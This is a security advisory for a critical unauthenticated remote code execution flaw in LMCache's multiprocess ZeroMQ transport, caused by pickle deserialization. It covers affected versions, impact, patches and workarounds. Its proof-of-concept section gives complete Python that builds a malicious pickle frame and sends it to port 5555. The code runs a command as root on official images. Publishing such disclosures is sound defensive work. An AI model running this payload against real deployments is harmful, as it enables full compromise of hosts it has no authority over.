---
id: "ghsa-w5f2-9q9c-ff4h"
title: "GHSA-w5f2-9q9c-ff4h: LMCache: Remote code execution via unsafe deserialization in multiprocess mode transport"
aliases:
  - "GHSA-w5f2-9q9c-ff4h"
  - "CVE-2026-105192"
order: 79738983
ghsa:
  id: "GHSA-w5f2-9q9c-ff4h"
  severity: "CRITICAL"
  published: "2026-10-16T20:08:44Z"
  modified: "2026-12-04T17:14:12Z"
  ecosystems:
    - "PyPI"
  packages:
    - "lmcache"
  cwes:
    - "CWE-306"
---

# GHSA-w5f2-9q9c-ff4h: LMCache: Remote code execution via unsafe deserialization in multiprocess mode transport

| Field | Value |
| --- | --- |
| Advisory | GHSA-w5f2-9q9c-ff4h |
| Aliases | CVE-2026-105192 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-306](https://cwe.mitre.org/data/definitions/306.html) |
| Published | 2026-10-16T20:08:44Z |
| Modified | 2026-12-04T17:14:12Z |
| Reviewed by GitHub | 2026-10-16T20:08:44Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | lmcache | introduced 0.3.9, fixed 0.5.6 |  |

## Details

##### Summary

LMCache is vulnerable to Unauthenticated Remote Code Execution via Pickle Deserialization on the Multiprocess ZMQ Transport



##### Details

LMCache multiprocess mode, also called distributed mode, opens an unauthenticated ZeroMQ ROUTER so worker processes can register and share KV cache blocks. The intended clients are sibling LMCache processes. There is no CURVE, ZAP, password, or message authentication on that socket. LMCache used only inside a vLLM process does not open this port. The transport binds to localhost unless the operator sets a routable address with --host, which is how multi-node deployments let peers connect. The 9.8 score is for that routable configuration. A stock single-host install that leaves the default bind is not reachable from other machines.

Messages on the socket are msgpack. Extension code 1 is registered for DeviceIPCWrapper and is passed to DeviceIPCWrapper.Deserialize in lmcache/v1/platform/base/ipc_wrapper.py, which calls pickle.loads. That hook runs from ext_hook in lmcache/v1/multiprocess/custom_types.py while the server is still decoding REGISTER_KV_CACHE arguments, before the handler runs. A single unauthenticated ZMQ DEALER message to the transport port (default 5555) therefore executes code as the user the LMCache process runs as. Official container images run that process as root.

The decode path shipped in v0.3.9. It has been fixed in 0.5.6.



##### Proof of concept

Step 1 - Start multiprocess mode bound to a routable address


This is the documented multi-node setting. The ZMQ transport listens on port 5555.

```
   python -m lmcache.v1.multiprocess.http_server \
    --http-host 127.0.0.1 --http-port 8080 \
    --host 0.0.0.0 --port 5555 \
    --l1-size-gb 0.25 --eviction-policy LRU \
    --hash-algorithm blake3 --instance-id mp-node-01
```
Step 2 - Build a REGISTER_KV_CACHE frame whose cache slot is a pickle


Payload slot 1 is a msgpack extension with code 1. The server unpickles that body while it is still decoding arguments. The command writes id to /tmp/zmq_pwn.

```
import os
import pickle
import msgspec
import zmq

class EvilPayload:
    def __init__(self, cmd):
        self.cmd = cmd
    def __reduce__(self):
        return (os.system, (self.cmd,))

evil_pickle = pickle.dumps(EvilPayload("id > /tmp/zmq_pwn 2>&1"))

REGISTER_KV_CACHE = 1
EXT_CODE = 1
NUM_PAYLOADS = 7
KVCACHE_INDEX = 1

b_uid = msgspec.msgpack.encode(0)
b_type = msgspec.msgpack.encode(REGISTER_KV_CACHE)
payloads = [msgspec.msgpack.encode(None)] * NUM_PAYLOADS
payloads[0] = msgspec.msgpack.encode(0)
payloads[KVCACHE_INDEX] = msgspec.msgpack.encode(
    [msgspec.msgpack.Ext(EXT_CODE, evil_pickle)]
)
frames = [b_uid, b_type, *payloads]
```
Step 3 - Send the frame


```
ctx = zmq.Context()
s = ctx.socket(zmq.DEALER)
s.connect("tcp://127.0.0.1:5555")
s.send_multipart(frames)
```
The pickle runs during argument decode. The server then logs a type error for REGISTER_KV_CACHE because the handler expected a DeviceIPCWrapper and received the return value of os.system. That error is after the command has already run.


Step 4 - Confirm the command ran as the LMCache user


```
cat /tmp/zmq_pwn
```
Expected output on an official image, where the process runs as root:

```
uid=0(root) gid=0(root) groups=0(root)
```

##### Impact

LMCache's multiprocess (MP) mode uses a ZeroMQ transport (port 5555 by default) that does not require authentication. Device IPC descriptors received on this transport were deserialized with `pickle.loads`. An attacker who can reach the transport port can send a single crafted message and execute arbitrary code with the privileges of the LMCache process.

By default the transport binds to localhost, and single-process (in-process) mode does not open the port. Deployments are exposed when the transport binds a routable address, as multi-node setups do. The project's example Kubernetes deployment bound all interfaces, and official container images ran as root, so deployments based on them should be treated as exposed.

Affected: 0.3.9 through 0.5.5, the 0.5.6 release candidates, and `dev` branch builds before PR #5644.


##### Patches

Fixed in **0.5.6**. Pickle has been replaced with versioned, typed MessagePack descriptors that are validated before use; the device wrapper type is selected from a fixed local allowlist, and there is no pickle fallback. Both the ZeroMQ and gRPC transport paths are covered.

The wire format has changed: upgrade all workers and servers together.

0.5.6 also binds the example Kubernetes deployment to localhost (PR #5684) and runs official images as a non-root user (PR #5685).

##### Workarounds

Until you can upgrade:

- Do not bind the transport to a routable address; keep it on localhost or a trusted cluster network.
- Restrict access to the transport port (5555 by default) with firewall rules or network policies.
- Run LMCache as a non-root user (build from the provided Dockerfile if needed).

If the transport port was ever reachable from an untrusted network, treat the host as potentially compromised: review connections to the port, check for unexpected processes or outbound connections from the LMCache process, rotate reachable credentials, and redeploy from clean images.

## References

- WEB: <https://github.com/LMCache/LMCache/security/advisories/GHSA-w5f2-9q9c-ff4h>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-105192>
- WEB: <https://github.com/LMCache/LMCache/pull/5644>
- WEB: <https://github.com/LMCache/LMCache/pull/5684>
- WEB: <https://github.com/LMCache/LMCache/pull/5685>
- WEB: <https://github.com/LMCache/LMCache/commit/160b6dec469edb765efd1fad42aca5a438b08bb5>
- WEB: <https://github.com/LMCache/LMCache/commit/62f74c417dfe1ba56761733fd25dc8209a192f20>
- WEB: <https://github.com/LMCache/LMCache/commit/767c7e367bbdc357c445cf7bd2ed259cff8d5865>
- WEB: <https://blog.lmcache.ai/en/2026/10/13/an-update-on-cve-2026-105192>
- PACKAGE: <https://github.com/LMCache/LMCache>
- WEB: <https://github.com/LMCache/LMCache/blob/v0.3.9/lmcache/v1/multiprocess/custom_types.py>
- WEB: <https://github.com/LMCache/LMCache/blob/v0.5.5/lmcache/v1/platform/base/ipc_wrapper.py>
- WEB: <https://github.com/LMCache/LMCache/releases/tag/v0.5.6>
- WEB: <https://research.jfrog.com/vulnerabilities/lmcache-is-vulnerable-to-unauthenticated-remote-code-execution-via-pickle-deserialization-on-the-multiprocess-zmq-transport-cve-2026-105192-jfsa-2026-001694382>
